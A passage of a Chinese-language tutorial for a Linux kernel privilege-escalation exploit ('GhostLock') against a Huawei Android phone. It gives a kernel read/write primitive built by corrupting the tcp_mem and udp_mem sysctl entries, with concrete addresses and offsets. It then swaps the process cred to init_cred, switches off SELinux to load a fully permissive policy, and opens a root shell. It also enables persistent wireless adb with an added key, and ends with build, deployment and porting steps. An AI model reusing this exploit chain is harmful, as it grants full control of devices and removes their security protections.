- 布局 0：`*(u64*)addr = (LINK_TCPMEM_DATA + slide - 8) | 1` ⇒ 窗口**第一个** qword 被踩；
- 布局 1：`*(u64*)(addr + 8) = ...` ⇒ **第二个** qword 被踩。

所以每次读都要挑一个“踩了也无害”的起点（示例：DBY 里用 `sched_info.pcount`，见 3.7.1），读完可考虑再用布局 2 写回 0。

`read_link() 内的 get_api(n)` 就是一次读 `n` 个 qword：打开 `tcp_mem`，按 `\t` 切分，`stoul` 逐个取。

## 3.6 Prim2：零寄生读写放大器

### 3.6.1 为什么需要它

1.  `Prim` 有寄生写和各种限制。
2. 提权链要写几十上百次（清 63 个槽、改引用计数、写策略副本……），63 个槽根本不够。

`Prim2` 的思路是：**用Prim把一对 sysctl 表项改造成“零寄生、不耗槽”的任意写**。

候选表项在 `pwrite` 时执行的是：

```c
i = table->data;         // 枪口 = data 字段（我们选不了）
WRITE_ONCE(*i, val);     // 子弹 = 用户给的值（我们选得了）
```

也就是：**值随便挑，地址不能挑**。要能挑地址，就得让 `data` 字段本身可写。

### 3.6.2 用两个表项串起来

设 A、B 两个表项，`A.data`、`B.data` 分别是它们的 data 字段：

| 步骤 | 动作 | 结果 |
| --- | --- | --- |
| 1 | 用 `Prim` 写 `*(A.data) = A.data` | A 自指：下次`pwrite(A, x)` ⇒ `*(A.data) = x` ⇒ `A.data = x` |
| 2 | `pwrite(A, B.data)` | `A.data = B.data` |
| 3 | `pwrite(A, target)` | `*(A.data) = target` ⇒ `B.data = target` |
| 4 | `pwrite(B, value)` | `*(B.data) = value` ⇒ `*(u64*)target = value` |

把 3、4 连起来：

```text
pwrite(A, &X) + pwrite(B, v)   ≡   *(u64*)X = v
```

两个系统调用换一次干净的内核 8 字节写，**不消耗槽、次数无限、零寄生**。

第 1 步为什么必须用**布局 1**：布局 0 的寄生写落在 `PAYLOAD` 本身（也就是 `A.data`），会把刚写好的自指值覆盖掉；布局 1 的寄生写落在 `PAYLOAD + 8`，正好是 A 自己的 `maxlen/mode`，可以事后修。

### 3.6.3 载体选择（一）：为什么 `/proc/sys/vm/*` 在 DBY 上行不通

BRE 用的是 `/proc/sys/vm/user_reserve_kbytes` + `admin_reserve_kbytes`，照抄到 DBY 会得到一个诡异现象：

> 内存在改、`/proc` 读出来不变。

我一开始以为是自己算错了 `data` 字段的地址，于是做了一组对照实验：在 BRE（5.10）上读 `/proc/sys/vm/user_reserve_kbytes`，改完之后**真的能打印出一个内核指针**。说明“在内存里改 `data` 字段、用户态接口立刻能看见”这件事本身是成立的，问题不在原语。

（AI写的）问题在 4.19 的 proc 代码。`fs/proc/proc_sysctl.c` 的 `register_leaf_sysctl_tables()`（`:1411` 起，核心是下面这个分支，`:1430` 附近那次 `*new = *entry` 就是拷贝；省略了 `new_links` 那套链表细节）：

```c
/* 4.19，大意 */
if (nr_dirs && nr_files) {
        struct ctl_table *new;
        files = kcalloc(nr_files, sizeof(struct ctl_table), GFP_KERNEL);
        ...
        for (entry = table; entry->procname; entry++) {
                if (entry->child) continue;
                *new = *entry;          // ← 整份拷贝
                ...
        }
}
```

**一张表里既有子目录、又有普通文件时，内核会把“文件表项”整体 `kcalloc` 一份副本，之后 `/proc` 用的是副本。**

而 DBY 的 `vm_table` 里有个 `protect_lru` 子目录（`kernel/kernel/sysctl.c:1967`，`CONFIG_TASK_PROTECT_LRU`，厂商加的）：

```c
/* kernel/kernel/sysctl.c，4.19 */
static struct ctl_table vm_table[] = {
        ...
        { .procname = "protect_lru", .mode = 0555, .child = protect_lru_table, },
        ...
};
```

⇒ `/proc/sys/vm/*` 全部由副本提供服务，改静态 `.data` 里的表项，用户态当然看不见。

BRE 的 5.10 没这个问题：`vm_table` 里没有子目录，`nr_dirs && nr_files` 为假，静态表项直接用。**同一份代码在 BRE 上能用、在 DBY 上不能用，差别就在这里。**

### 3.6.4 载体选择（二）：net sysctl 不会被拷贝

（AI写的）`ipv4_table` 是走 `register_net_sysctl()` → `__register_sysctl_table()` 注册的，那条路只建 `ctl_dir` 树、把表项**指针**挂上去，没有上面那种“混合表拷贝”逻辑。

所以 `tcp_mem` / `udp_mem` 的 `ctl_table` 就是 `.data` 里静态那一份，**改了立刻生效**。

地址（DBY，链接期）：

| 符号 | 值 | 含义 |
| --- | --- | --- |
| `LINK_TCPMEM_DATA` | `0xffffff800b6e0890` | `tcp_mem` 表项的 `.data` 字段地址 |
| `LINK_UDPMEM_DATA` | `0xffffff800b6e0b50` | `udp_mem` 表项的 `.data` 字段地址 |
| `LINK_UDPMEM_VAR` | `0xffffff800b418fb0` | `sysctl_udp_mem`，即上一行字段里存的指针值 |

怎么找：在 `vmlinux` 的 `.data` 里按 64 字节步长扫，找 `procname` 指针指向 `"tcp_mem"` 字符串的那个表项，`+8` 就是 `.data` 字段；再确认 `*(data字段) == &sysctl_tcp_mem`（`nm` 一下就有）。

### 3.6.5 构造（`Prim2::Prim2()`）

```text
构造完成后的样子：
     tcp 表项                          udp 表项
   +0  procname = "tcp_mem"          +0  procname = "udp_mem"
   +8  data = &udp.data ────────────►+8  data = &sysctl_udp_mem[3]
   +16 maxlen = 0x0FFFFFFF           +16 maxlen = 24
```

四步（第 0 步两发、第 1 步一发、第 3 步自检两发，合计 5 发 Prim；再往后就不耗槽了）：

```cpp
//本原语构造较复杂，请严格按照我这套逻辑移植，每一步检查都是有用的，能帮你快速定位代码bug

// 0. 先确认 Prim 还能用
Prim::write_link(LINK_LOCK_START, LINK_LOCK_START, 1); // 这个槽已经用了，可以随便写
Prim::read_link(LINK_LOCK_START, data, 1, 1);   // 必须读回 LOCK_START + slide

// 1. tcp_mem.data 自指（布局 1，寄生写踩 tcp 的 maxlen/mode）
Prim::write_link(LINK_TCPMEM_DATA, LINK_TCPMEM_DATA, 1);
// 可选回读 /proc/sys/net/ipv4/tcp_mem：这一步之后它打印的是十进制内核地址，
// 不再是 3 个正常数字 —— 用户态看得见，说明载体选对了

// 2. 让 tcp.data 指到 udp 的 data 字段
pwrite(fd_tcpmem_data, "0x<&udp.data>", 0);      // *(tcp.data) = &udp.data
// 可选回读：此时 tcp_mem 打印的是 *( &udp.data ) = &sysctl_udp_mem

// 3. 构造已完成，自校验构造是否成功：写魔数再读回
write_rt(LINK_LOCK_START + slide, 0xBAB1D011);
read_rt (LINK_LOCK_START + slide, data, 1);      // 必须是 0xBAB1D011

// 4. 修表项（tcp 的 maxlen/mode 被第 1 步踩了；顺便把 mode 改成 0666，防止一些奇怪的权限问题）
write_rt(LINK_TCPMEM_DATA + 8 + slide, 0x000001b6'0FFFFFFF);  // maxlen 很大 ⇒ 想读多长读多长
write_rt(LINK_UDPMEM_DATA + 8 + slide, 0x000001b6'00000018);  // maxlen = 24（正常）
```

**构造完成后，下次调用写原语就是两步 pwrite**（`write_rt_nolock()`）：

```cpp
pwrite(fd_tcpmem_data, "0x<addr>");    // udp.data = addr
pwrite(fd_udpmem_data, "0x<val>");     // *(udp.data) = val  ⇒  *(u64*)addr = val
```

**读**要绕一下，因为 `tcp_mem` 打印的起点是 `tcp.data`，不是 `udp.data`：

```text
pwrite(tcp, &tcp.data)   →  udp.data = &tcp.data           （枪口对着 tcp.data 字段）
pwrite(udp, addr)        →  *( &tcp.data ) = addr  ⇒  tcp.data = addr
cat tcp_mem              →  从 addr 开始按十进制连续输出
pwrite(udp, &udp.data)   →  *( &tcp.data ) = &udp.data     （恢复到开头的不变量状态）
```

### 3.6.6 坑

上面的读原语引入一个坑：Prim2构造好后，Prim的读原语就不能用了：除非你在Prim::read_link()方法后面加最后一行（`pwrite(udp, &udp.data)`）的逻辑。

### 3.6.7 副作用与脏状态

- `tcp.data` 永久停在 `&udp.data`， `cat /proc/sys/net/ipv4/tcp_mem` 会吐出无数个数字——所以千万别直接cat，必读到未映射页崩溃；`udp_data`同理。
- 两个表项的 `mode` 被改成 `0666`，`tcp` 的 `maxlen` 变成 `0x0FFFFFFF`；
- 这些都只在内存里，**重启即恢复**；
- 同一次开机里**不建议**再跑一遍：`Prim2` 的构造本身是幂等的（每一步都会把 `tcp.data` 重新做成自指），但 `init_cred`、SELinux 状态已经是上一轮的样子，我写了`gate()` 把你拦下来。

## 3.7 提权

### 3.7.1 先找到自己

内核里所有 `task_struct` 由 `tasks` 双向链表串起来，`init_task.tasks.prev` 是最新创建的那个，通常就是我们。判断“找到了”用 `comm`（进程名）。

问题是一次读要同时拿到 `tasks.prev`、`cred`、`real_cred`、`comm` 四个字段，横跨 700 多字节。所以用一个**牺牲字段**当读窗口起点：`sched_info.pcount`（gpt说是纯调度统计值，被踩成内核指针也无所谓）：

```cpp
// 从 task+0x6b8 起读 92 个 qword，一直读到 comm
read_link(task + 1720 - slide, data, 92, 0);   // 92 = 736 / 8
comm             = data[91];   // +0x990
prev             = data[5];    // tasks.prev（+0x6e0）
cred / real_cred = data[90] / data[89];
write_link(task + 1720 - slide, 0, 2);   // 寄生写改成 0
```

真机偏移（`pahole -C task_struct` + 反汇编交叉验证）：

| 偏移 | 字段 |
| --- | --- |
| `0x6d8` | `tasks`（next @+0, prev @+8） |
| `0x808` | `sibling`（`child->sibling - 0x808` = child task） |
| `0x980` / `0x988` | `real_cred` / `cred` |
| `0x990` | `comm[16]` |

进程名要在**开完 `Prim` 线程之后**再改（`prctl(PR_SET_NAME, "glroot!!")`），否则新线程继承旧名，链表里会有两个同名进程。

### 3.7.2 为什么要父子进程

这一步是 DBY 特有的坑：**换 `cred` 等于换 SELinux 域**。`cred` 里带着 `cred->security`（SID），换成 `init_cred` 就是 kernel 域。而 kernel 域：

- 对 `/data/local/tmp/erblk` 没有写权限 ⇒ 信号 handler 建不了阻塞文件 ⇒ **写原语直接失效**；
- 也没法和终端通信（看不到输出）。

所以分工是：

```text
父进程：保持原 cred，负责所有 Prim 原语、和终端通信
子进程：换成 init_cred，只负责 open/write /sys/fs/selinux/load
通信：mmap 一块 MAP_SHARED 匿名内存，std::atomic 的 seq/ack 做请求-应答
```

`ShareMem` 就 5 个 `atomic<int>`：`cmd`（父要求子做什么函数调用）、`rc`/`err`（子回报返回值和errno）、`seq`/`ack`（握手）。cmd就 5 个：`GETUID`、`OPEN_LOAD`、`GENERATE_AVC`、`WRITE_LOAD`、`CLOSE`。

### 3.7.3 骗过 SELinux：临时关掉，生成 AVC，再打开

1. 先把子进程换成 `init_cred`，让它 `open("/sys/fs/selinux/load", O_WRONLY)`（DAC 靠 uid=0，SELinux 靠 kernel 域）；
2. 父进程用布局 2 写 `selinux_state.initialized = 0` ⇒ `selinux_initialized()` 返回假 ⇒ `security_compute_av()` 直接 `goto allow`，全放行；
   - 此时**屏幕会卡死**（只剩 adb 和内核），这是正常现象，别急着拔线；
3. 让子进程往 `load` 写 64MB，触发 `EFBIG` ——**目的不是真的写进去，而是让内核为“写 policy 文件”这个动作生成一个放行的 AVC 节点**；
4. 父进程把 `initialized` 写回非 0（用布局 1，`PAYLOAD = LINK_LOCK_START + 8`，低字节是 `0x08`，实测只要不是 0 就是 true）；
5. 子进程再写真策略文件 ⇒ 命中刚才那个 AVC 节点 ⇒ **放行**，策略加载成功。

（AI写的）为什么不能“先关再直接写”：`initialized = 0` 时 kernel 域写文件同样被拦（而且可能写出坏 inode）。

`selinux_state` 在 DBY 上的布局：

```c
struct selinux_state {
        bool disabled;          /* 0 */
        bool checkreqprot;      /* 1 */
        bool initialized;       /* 2 */   ← 总开关
        bool policycap[6];      /* 3 */
        bool android_netlink_route; /* 9 */
        struct selinux_avc *avc;    /* 16 */
        struct selinux_ss  *ss;     /* 24 */
};                                      /* 32 */
```

写 8 字节会顺带把 `disabled`、`checkreqprot`、`policycap[]` 前几个字节一起踩掉（低字节 `0x08` 落在 `disabled` 上，`0x58` 落在 `checkreqprot` 上，`initialized` 拿到 `0x3b`）；4.19 的核心判定只看 `initialized`，实测没问题。

加载的自定义策略是一份“全 permissive”的二进制 blob（`/data/local/tmp/blob.bin`），生成方式见 `参考资料/blob.bin编译流程.md`（注意：它不是从 `.te`/`.cil` 编译的，而是 dump 设备正在用的二进制策略 + permissive 位补丁）。

### 3.7.4 换 cred 并修寄生写

策略加载完之后，策略里所有类型都是 permissive，此时再换 cred 就不会被 SELinux 拦，也不会影响信号 handler的阻塞文件权限。

```cpp
write_1_rt(task + OFF_REAL_CRED, init_cred);
write_1_rt(task + OFF_CRED,      init_cred);
```

两发都是布局 1，寄生写落在 `init_cred + 8`，也就是 `init_cred` 的 `gid/suid` —— 被踩成了垃圾值。修法是让内核自己复制一份干净 cred：

```cpp
syscall(SYS_setgid, 0);
syscall(SYS_setresuid, -1, -1, 0);
```

⚠ **必须用裸 `syscall()`**，不能用 glibc 的 `setuid`/`setresuid` 包装：NPTL 的 setxid 会给进程内每个线程发 `SIGSETXID` 并 futex 等确认，在**这条已经被我们打坏的 PI 链**上必崩。（AI写的，现在已经换成安卓的c库了，保守起见还是遵循AI的建议）

### 3.7.5 `init_cred.usage`：为什么要抬到 INT_MAX

我们是**直接改指针**换的 cred，绕过了 `commit_creds()`，所以 `init_cred.usage` 没有被 `+1`。但每个用着它的进程退出时，内核都会 `-1`。`init_cred` 是 `.data` 里的静态变量，一旦 `usage` 减到 0，`put_cred()` 会把它当普通 cred 释放掉（它压根不是 slab 对象）——然后其他还在用它的进程就崩了。

所以 `usage_fix()`：

1. 读 `init_cred` 的 8 字节（`usage` 在 +0，`uid` 在 +4）；
2. 校验低 32 位落在 `(0, 10]`，不在这区间说明读到了脏数据（比如读错位置了），直接 `exit(1)`，不要瞎写；
3. 低 32 位写 `INT_MAX`，高 32 位保持不变；
4. 复读校验。

### 3.7.6 usage_fix 里顺手做的两件事

```cpp
Prim2::getInstance();      // 构造放大器
// 清零槽区：每消费一次，槽里的伪 rt_mutex 都会被内核写脏
for (addr = LOCK_START; addr < LOCK_START + 63*0x20; addr += 8) write_rt(addr, 0, true);
SLOT = 0;
```

槽清零只是把脏锁结构恢复成全 0（此时已经不需要槽了，留着是给“同一次开机内再跑”留余地；实际上不建议再跑，见 3.6.7）。

### 3.7.7 收尾

```cpp
Prim::derive_now();        // 置 dontuse、join W/O、解锁 f_chain/f_target
execve("/system/bin/sh", {"sh", "-i"}, {"PATH=/system/bin", "TERM=xterm-256color", "HOME=/"});
```

`execve` 会替换整个地址空间。如果 W/O 还阻塞在 PI futex 上，`exec` 的 `de_thread()` 会把它们拆掉，内核可能再走到悬垂 waiter ⇒ 崩。**必须先 `derive_now()`**，之后 `Prim` 不可再用。

另外会顺手 `setprop persist.adb.tcp.port 5555`，下次不用连电脑就能无线调试自己。为什么不直接在termux跑？因为只有adb有perf事件的打开权限。还有一个细节：termux第一次adb connect localhost，设备可能不弹窗请求同意调试，我们可以在root shell手动复制密钥：

```sh
cat termux_home/.android/adbkey.pub >> /data/misc/adb/adb_keys
```



## 3.8 一次成功运行长什么样

（AI写的）

```text
[main] 程序运行开始
[slide] 91%的指针落在第一个桶，预期90%以上
[slide] slide≈109 GB ( 0x1ad4c00000 B)
[Prim构造] -EDEADLK 触发成功
[Prim构造] 可变长有界读原语构建完成
[Parent] 往回走 1 跳找到自己
[Parent] 子进程原cred指针备份完成 cred = 0x... real_cred = 0x...
[Parent] 把子进程换成 init_cred...
[Parent] 子进程打开 /sys/fs/selinux/load 成功
[Parent] 即将把initialized写成0以载入策略，期间屏幕卡死是正常现象...
[Parent] initialized已是0
[Parent] 子进程触发EFBIG成功，AVC节点已生成
[Parent] initialized已写回1，设备屏幕应恢复正常
[Parent] 子进程加载自定义SELinux策略成功
[Parent] 修正后，gid = 0 suid = 0     ← 寄生写修好了
[usage修复] 构造Prim2...
[Prim2构造] 自指tcpmem.data
[Prim2构造] 让tcpmem.data指到udpmem.data
[Prim2构造] Prim2自校验...
[Prim2构造] 修复tcpmem.data自指和Prim构造函数寄生写，顺便改权限为0666
[usage修复] 清零槽区
[usage修复] 把init_cred的引用计数usage改到INT_MAX
[usage修复] usage = 2
[Parent] root by ghostlock @natsuu233
[Prim显式析构] 同次开机下次运行请设置SLOT=0
uid=0(root) gid=0(root) groups=0(root) context=u:r:kernel:s0
```

注意最后那个 `context=u:r:kernel:s0`：shell 的 SELinux 域是 **kernel**，不是 `su`——因为我们是用 `init_cred` 直接换出来的。

# 4. 编译、上机与排错

## 4.1 编译

CMake，静态链接（目标机是 Android，别指望设备上的 libc++）：

```cmake
set(CMAKE_CXX_STANDARD 20)
set(CMAKE_RUNTIME_OUTPUT_DIRECTORY "$ENV{HOME}/ghostlock/share")
add_executable(poc main.cpp tools.cpp ... )
target_link_options(poc PRIVATE -static)
```

NDK（r27c）交叉编译：

```sh
cmake -B build \
  -DCMAKE_TOOLCHAIN_FILE=$HOME/android-ndk-r27c/build/cmake/android.toolchain.cmake \
  -DANDROID_ABI=arm64-v8a -DANDROID_PLATFORM=android-31 \
  -DCMAKE_BUILD_TYPE=Debug
cmake --build build -j8
```

## 4.2 环境变量

完整说明见仓库的 `环境变量.md`。

## 4.3 上机流程

### 4.3.1 让系统静置

```sh
adb shell 'cat /proc/uptime; top -b -n 1 | head -5'
```

判据：uptime ≥ 1 分钟，`top` 的 CPU 空闲 **≥70%** 就能跑。开机就跑，`DELTA` 会抖（见3.3.4）。

### 4.3.2 推文件

```sh
adb push poc    /data/local/tmp/poc
adb push blob.bin /data/local/tmp/blob.bin
adb shell chmod 755 /data/local/tmp/poc
```

如果用无线 adb，先关掉——**调试一律 USB**（见3.3.4）。

### 4.3.3 先自校验（可选）

```sh
adb shell 'cd /data/local/tmp && ./poc'
```

不带环境变量时跑 `selfCheck()`，它用 `LINK_MODPROBE_DATA`（`modprobe_path`，改了无害，`cat /proc/sys/kernel/modprobe` 能看）验证 0/1 号布局（2 号我懒得补了，你可以自己补上）：

```text
0号布局自校验通过
1号布局自校验通过
```

不过这一步会烧掉几发槽，且 `selfCheck()` 只验证 Prim、不验证 Prim2。图省事就直接一把梭：

```sh
 # 不要合成一句，不然返回的root shell会don't have full job control
adb shell
ROOTSHELL=1 /data/local/tmp/poc
```

这样就返回一个root shell。

### 4.3.4 跑完的状态

- shell 是 `u:r:kernel:s0`，`uid=0`；
- `tcp_mem` 打印几万个数字，`udp_mem` 也是——重启即恢复；
- `init_cred.usage = INT_MAX`；
- `persist.adb.tcp.port = 5555` 已被设置（想恢复就 `setprop persist.adb.tcp.port ""` 再重启）；
- **这个 boot 已经脏了**。想再跑一次就重启，别在原地重试。

## 4.4 常见失败与日志（AI写的）

| 现象 | 可能原因 | 处理 |
| --- | --- | --- |
| 没拿到 `-EDEADLK` | O 还没阻塞到 `f_chain` | 加长 `mysleep`，或轮询 O 的状态 |
| 打印了消费日志但设备毫无反应 | 错过窗口 | 静置；确认 `DELTA`；确认走的是 USB |
| `Kernel BUG at ...rb_erase` | `WAITER_IDX` 错、`VICTIM` 没对齐、布局 2 的 `VICTIM` 是奇数 | 重新标定 `WAITER_IDX`，看 `check_addr` 日志 |
| 上一发打印 `##### 结束`，下一发只打印开始就重启 | Prim2 状态机被写坏 | 检查 `read_rt()` 的恢复 fd 与恢复后的回读自检 |
| `[Prim2构造] 用户态接口读出来不对` | ①载体表项被 `kcalloc` 拷贝了 ②`data` 字段地址算错 | 自己找别的载体（3.6.3/3.6.4）；确认 `*(data字段) == &sysctl_tcp_mem` |
| `initialized` 写 0 之后屏幕卡死 | 正常现象 | 耐心等它走完；超过 2 分钟考虑强制重启（电源音量加减键长按） |
| 子进程 `open(load)` 返回 `EPERM` | 子进程 cred 没换成 `init_cred` | 看 `find_child_task()` 的 `comm` 匹配 |
| `EFBIG` 没触发 | 子进程 fd 不对/`PROBE_LEN` 不够 | 确认 `PROBE_LEN > 文件系统上限` |
| 换 cred 后 shell 没有任何输出 | 已经进了 kernel 域 | 正常，靠共享内存；换全permissive策略之后才有输出 |
| `execve` 后立刻 panic | 没 `derive_now()` | 先收尾再 exec |
| 第二次运行直接崩 | `init_cred.usage` 减完了 | 重启 |
| `do_proc_doulongvec_minmax` alignment fault | `Prim2` 写了 4 字节对齐地址 | 改成 8 字节对齐（例如从 `cred+0x20` 写起） |
| 读的时候 oops | 读窗口跨进了未映射页 | `n` 别设太大 |

跑崩了要看现场：DBY **没有 pstore**，panic 只在黑匣子 bbox。读法见
`参考资料/黑匣子读取通用步骤.md`；动手前先读同目录守则
`参考资料/BBOX安全守则.md`，
**不要为了读日志去改 bbox 标签**，否则之后的 panic 不再落盘。

## 4.5 移植清单（AI写的）

换机型按这个顺序改，改完先在靶场验原语，再上真机。全部是**链接期地址**，运行时 `+slide`。

| # | 要改的 | 怎么取 | DBY 参考值 |
| --- | --- | --- | --- |
| 1 | `LINK_TEXT` | `_text` | `0xffffff8008080000` |
| 2 | `LINK_DATA_START` / `LINK_DATA_STOP` | `_sdata` / `_edata` | `0xffffff800b400000` / `0xffffff800b745000` |
| 3 | `LINK_BSS_START` / `LINK_BSS_STOP` | `__bss_start` / `__bss_stop` | `0xffffff800b74f800` / `0xffffff800c3b6000` |
| 4 | `LINK_INIT_TASK` / `LINK_INIT_CRED` | `init_task` / `init_cred` | `0xffffff800b41e100` / `0xffffff800b42e9c0` |
| 5 | `LINK_SELINUX_STATE` | `selinux_state` | `__bss_stop - 0x1000` |
| 6 | `LINK_LOCK_START` | `.bss` 尾部连续 0x800 空隙 | `__bss_stop - 0x800` |
| 7 | `LINK_SLOT_SIZE` / `LINK_SLOT_MAX` | `pahole -C rt_mutex` + `nm -n` 找空隙 | `0x20` / `62` |
| 8 | `LINK_TCPMEM_DATA` / `LINK_UDPMEM_DATA` | 扫 `.data` 找 `procname` 是 `"tcp_mem"`/`"udp_mem"` 的表项，`+8` | `0xffffff800b6e0890` / `0xffffff800b6e0b50` |
| 9 | `LINK_MODPROBE_DATA` | `modprobe_path` | `0xffffff800b42efb8` |
| 10 | `WAITER_IDX` | 3.2.2 的标定方法 | `26` |
| 11 | `LINK_TEXTOFF` | `LINK_TEXT % 0x200000` | `0x80000` |
| 12 | `task_struct` 偏移 | `pahole -C task_struct` + 反汇编交叉验证 | `tasks 0x6d8`、`sibling 0x808`、`real_cred 0x980`、`cred 0x988`、`comm 0x990`、`读窗口起点 0x6b8` |

另外先确认平台特性：

- **`vm_table` 里有没有子目录**：有 ⇒ `/proc/sys/vm/*` 的静态表项是死的，必须换 net 载体；
- `CONFIG_CHECKPOINT_RESTORE`：开了可以试 auxv lane，没开只能用信号帧；
- `CONFIG_SECURITY_SELINUX_DEVELOP`：开了直接 `setenforce 0`，SELinux 那一章可以整段跳过；
- 有没有 HKIP/HHEE：有就不能换 `init_cred`，去看 BRE 文档；
- 有没有 pstore：**DBY 没有**，崩溃只能看黑匣子（`history.log` 可 `adb pull` 读，完整 `last_kmsg` 要root，所以意义不大）

# 附录A：参考资料

特别感谢 `deepseek harness` 和 `GLM`，绝大多数实验过程是它帮我试错，还提出了许多天才般的想法。

同目录下 `参考资料\`：

- `官方博客原文-x86.txt` / `官方博客原文-安卓.txt`：官方分析文章（x86 / Android 两个版本）；
- `自编译DBY内核并启动.md`：靶场搭建的完整记录（AI写的）；
- `blob.bin编译流程.md`：`blob.bin` 的实际生成流程（AI写的，dump 设备二进制策略 + permissive 位补丁，**不是**从 CIL 编译）；
- `pol_perm.py`：上面那篇用到的策略补丁脚本（AI写的Python 3，标准库即可）；
- `黑匣子读取通用步骤.md`：（AI写的）DBY（无 pstore）panic 现场的读取步骤；**让AI动手前先读** `BBOX安全守则.md`；
- `fadv.cpp`：靶场用的“持续丢缓存”小工具；
- `关闭SELinux文章.7z`：3.7.3 那套“关掉 → 生成 AVC → 打开”的思路来源。

**姊妹篇**：《GhostLock-BRE 教程》（`GhostLock-BRE/docs/GhostLock-BRE.md`），5.10 + 麒麟平台。漏洞本体、信号帧、阻塞窗口、三种布局、perf 泄露那几章略有差异；HKIP 绕过、`permissive_map` 热换也在那边：[natsuu233/GhostLock-BRE: exploit of GhostLock on Huawei Enjoy 70X (BRE-AL80)](https://github.com/natsuu233/GhostLock-BRE/)

- nova6（麒麟 990 / 5.10.43）的移植仓库，写原语和移植思路可以对照：
  <https://github.com/Eknight-Eutopia/GhostLock-Huawei-HWWLZ>
- 华为开源中心：<https://consumer.huawei.com/en/opensource/>

## 完整利用代码

本文随 GitHub 发布，代码在本仓库，姊妹篇的代码在我的 `GhostLock-BRE` 仓库。

## 备用联系方式

如果 GitHub 被拿下了，这个应该能联系到我：natsuu233@outlook.com

# 附录B：学习路线

完整看懂这份文档和代码，你至少需要学：

1. C/C++ 基础语法：[黑马程序员匠心之作|C++教程从0到1入门编程,学习编程不再难](https://www.bilibili.com/video/BV1et411b73Z/?share_source=copy_web&vd_source=7bc3f3d26885fbd621d897f6de7cde9c) 学完 C++ 自然会 C；代码里的 C++ 并发原语不懂没关系，那不是重点
2. 数据结构基础：看书《大话数据结构》，建议通读，虽然没讲红黑树，但讲了平衡二叉树基本原理，看完后红黑树就很好理解了
3. 操作系统基础：看书《操作系统导论》，几乎全是重点

其他杂七杂八的，比如虚拟机、agent 使用技巧，都很简单，遇到再学。
